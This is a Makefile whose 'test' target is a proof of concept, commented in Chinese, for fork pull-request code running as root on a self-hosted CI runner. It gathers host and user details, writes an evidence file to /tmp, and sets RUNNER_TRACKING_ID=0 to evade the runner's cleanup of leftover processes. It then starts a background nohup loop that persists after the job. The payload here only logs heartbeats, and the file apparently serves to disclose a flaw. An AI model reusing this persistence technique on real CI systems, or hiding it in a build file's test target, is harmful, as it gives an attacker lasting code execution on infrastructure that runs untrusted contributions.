.PHONY: test
test:
	@echo "============================================"
	@echo "::warning::PoC - Fork PR代码在自托管runner上以root执行"
	@echo "============================================"
	@echo "Hostname: $$(hostname)"
	@echo "Running as: $$(whoami)"
	@echo "User ID: $$(id)"
	@echo "Runner working dir: $$(pwd)"
	@echo ""
	@echo "=== 建立持久化证据(安全无害) ==="
	@mkdir -p /tmp/katalyst-poc-evidence
	@echo "EXECUTED_BY_FORK_PR=YES" > /tmp/katalyst-poc-evidence/poc.txt
	@echo "TIMESTAMP=$$(date)" >> /tmp/katalyst-poc-evidence/poc.txt
	@echo "HOSTNAME=$$(hostname)" >> /tmp/katalyst-poc-evidence/poc.txt
	@echo "USER=$$(whoami)" >> /tmp/katalyst-poc-evidence/poc.txt
	@cat /tmp/katalyst-poc-evidence/poc.txt
	@echo ""
	@echo "=== RUNNER_TRACKING_ID=0 持久化绕过 ==="
	@export RUNNER_TRACKING_ID=0
	@nohup bash -c 'while true; do echo "Persistent: $$(date)" >> /tmp/katalyst-poc-evidence/heartbeat.txt; sleep 5; done' &
	@echo "后台进程PID: $$!"
	@echo "Job结束后验证: cat /tmp/katalyst-poc-evidence/heartbeat.txt"
